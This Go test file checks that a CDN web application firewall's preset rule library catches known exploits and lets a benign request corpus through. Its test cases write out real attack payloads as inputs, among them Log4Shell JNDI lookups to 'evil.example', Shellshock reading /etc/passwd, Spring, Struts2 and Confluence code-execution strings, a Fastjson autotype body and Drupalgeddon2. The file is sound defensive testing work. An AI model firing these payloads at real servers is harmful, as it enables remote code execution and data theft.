package biz

import (
	"encoding/base64"
	"encoding/json"
	"net/url"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"
	"time"

	"cdn-go/pkg/wafseed"
)

func seedRules(t *testing.T) map[string]WAFRule {
	t.Helper()
	rules, err := ParseWAFSubscription(wafseed.BuiltinJSON())
	if err != nil {
		t.Fatalf("the preset library must be a valid subscription: %v", err)
	}
	out := map[string]WAFRule{}
	for _, r := range rules {
		out[r.ID] = r
	}
	return out
}

func seedHits(rules map[string]WAFRule, req WAFRequest) []string {
	var hits []string
	for id, r := range rules {
		if r.Enabled() && MatchWAFRule(r, req) {
			hits = append(hits, id)
		}
	}
	sort.Strings(hits)
	return hits
}

func attackRequest(path, query string) WAFRequest {
	return WAFRequest{Host: "example.com", Scheme: "https", Method: "GET", Path: path, URI: path + "?" + query, Now: time.Unix(1797417045, 0)}
}

// §9.14: the preset library "已知漏洞防护" holds example rules that catch what they are named for.
func TestM709PresetLibraryCatchesTheKnownExploits(t *testing.T) {
	rules := seedRules(t)
	if len(rules) < 15 {
		t.Fatalf("only %d preset rules", len(rules))
	}
	cases := []struct {
		name string
		req  WAFRequest
		want string
	}{
		{"log4shell in a header", func() WAFRequest {
			r := attackRequest("/", "")
			r.Headers = map[string][]string{"user-agent": {"${jndi:ldap://evil.example/a}"}}
			return r
		}(), "log4shell"},
		{"log4shell in the query, encoded", attackRequest("/x", "q="+url.QueryEscape("${JNDI:ldap://e/a}")), "log4shell"},
		{"log4shell obfuscated", attackRequest("/x", "q=${${lower:j}ndi:ldap://e/a}"), "log4shell-obfuscated"},
		{"text4shell", attackRequest("/x", "q=${script:javascript:java.lang.Runtime}"), "text4shell"},
		{"spring4shell", attackRequest("/x", "class.module.classLoader.resources.context.parent.pipeline.first.pattern=1"), "spring4shell"},
		{"spring cloud function", func() WAFRequest {
			r := attackRequest("/functionRouter", "")
			r.Headers = map[string][]string{"spring.cloud.function.routing-expression": {"T(java.lang.Runtime).getRuntime().exec('id')"}}
			return r
		}(), "spring-cloud-function"},
		{"actuator", attackRequest("/actuator/gateway/routes", ""), "spring-gateway-actuator"},
		{"shellshock", func() WAFRequest {
			r := attackRequest("/cgi-bin/status", "")
			r.Headers = map[string][]string{"user-agent": {"() { :;}; /bin/cat /etc/passwd"}}
			return r
		}(), "shellshock"},
		{"struts2", attackRequest("/x.action", "redirect:${#a=1}"), "struts2-ognl"},
		{"thinkphp", attackRequest("/index.php", "s=/Index/\\think\\app/invokefunction&function=call_user_func_array"), "thinkphp-rce"},
		{"phpunit", attackRequest("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", ""), "phpunit-eval-stdin"},
		{"confluence", attackRequest("/"+url.PathEscape("${@java.lang.Runtime@getRuntime().exec('id')}")+"/", ""), "confluence-ognl"},
		{"fastjson", func() WAFRequest {
			r := attackRequest("/api", "")
			r.Body = `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://e/x"}`
			return r
		}(), "fastjson-autotype"},
		{"drupalgeddon2", attackRequest("/user/register", "element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax&mail[#post_render][]=exec"), "drupalgeddon2"},
		{"git directory", attackRequest("/.git/config", ""), "sensitive-files"},
		{"env file", attackRequest("/app/.env", ""), "sensitive-files"},
		{"database dump", attackRequest("/backup/site.sql", ""), "sensitive-files"},
		{"weblogic", attackRequest("/console/css/%252e%252e%252fconsole.portal", ""), "weblogic-double-encoding"},
		{"traversal is only observed", attackRequest("/download", "file=../../etc/passwd"), "path-traversal-observe"},
		{"scanner", func() WAFRequest {
			r := attackRequest("/", "")
			r.Headers = map[string][]string{"user-agent": {"sqlmap/1.7"}}
			return r
		}(), "scanner-ua-observe"},
	}
	for _, c := range cases {
		hits := seedHits(rules, c.req)
		found := false
		for _, h := range hits {
			found = found || h == c.want
		}
		if !found {
			t.Errorf("%s: %q not among %v", c.name, c.want, hits)
		}
	}
	for id, r := range rules {
		if (id == "path-traversal-observe" || id == "scanner-ua-observe") != (r.Action == "observe") {
			t.Errorf("%s: only the two noisy rules observe, got %s", id, r.Action)
		}
	}
}

// The preset library must not catch ordinary traffic: the WAF sample corpus (M7-11) passes through it.
func TestM709PresetLibraryLeavesTheOrdinaryCorpusAlone(t *testing.T) {
	rules := seedRules(t)
	dir := "../../../../../../edge/test/waf-corpus/benign"
	files, err := filepath.Glob(dir + "/*.json")
	if err != nil || len(files) == 0 {
		t.Fatalf("corpus not found: %v", err)
	}
	checked := 0
	for _, file := range files {
		raw, err := os.ReadFile(file)
		if err != nil {
			t.Fatal(err)
		}
		var generic []map[string]any
		if err = json.Unmarshal(raw, &generic); err != nil {
			t.Fatal(err)
		}
		for _, g := range generic {
			s := struct {
				ID, Kind, Name, Value string
			}{}
			s.ID, _ = g["id"].(string)
			s.Kind, _ = g["kind"].(string)
			s.Name, _ = g["name"].(string)
			s.Value, _ = g["value"].(string)
			if b, ok := g["value_b64"].(string); ok {
				decoded, _ := base64.StdEncoding.DecodeString(b)
				s.Value = string(decoded)
			}
			req := WAFRequest{Host: "example.com", Scheme: "https", Method: "GET", Path: "/", URI: "/", Now: time.Unix(1797417045, 0)}
			switch s.Kind {
			case "path":
				req.Path, req.URI = s.Value, s.Value
			case "arg":
				req.URI = "/?" + s.Name + "=" + url.QueryEscape(s.Value)
				req.Args = map[string][]string{s.Name: {s.Value}}
			case "header":
				req.Headers = map[string][]string{strings.ToLower(s.Name): {s.Value}}
			case "cookie":
				req.Headers = map[string][]string{"cookie": {s.Name + "=" + s.Value}}
				req.Cookies = map[string][]string{s.Name: {s.Value}}
			case "form":
				req.Method, req.Body = "POST", s.Name+"="+url.QueryEscape(s.Value)
				req.Args = map[string][]string{s.Name: {s.Value}}
			case "body", "json":
				req.Method, req.Body = "POST", s.Value
			default:
				continue
			}
			for _, hit := range seedHits(rules, req) {
				if rules[hit].Action == "protect" {
					t.Errorf("%s: an ordinary sample is blocked by %s", s.ID, hit)
				}
			}
			checked++
		}
	}
	if checked < 400 {
		t.Fatalf("only %d samples checked", checked)
	}
}
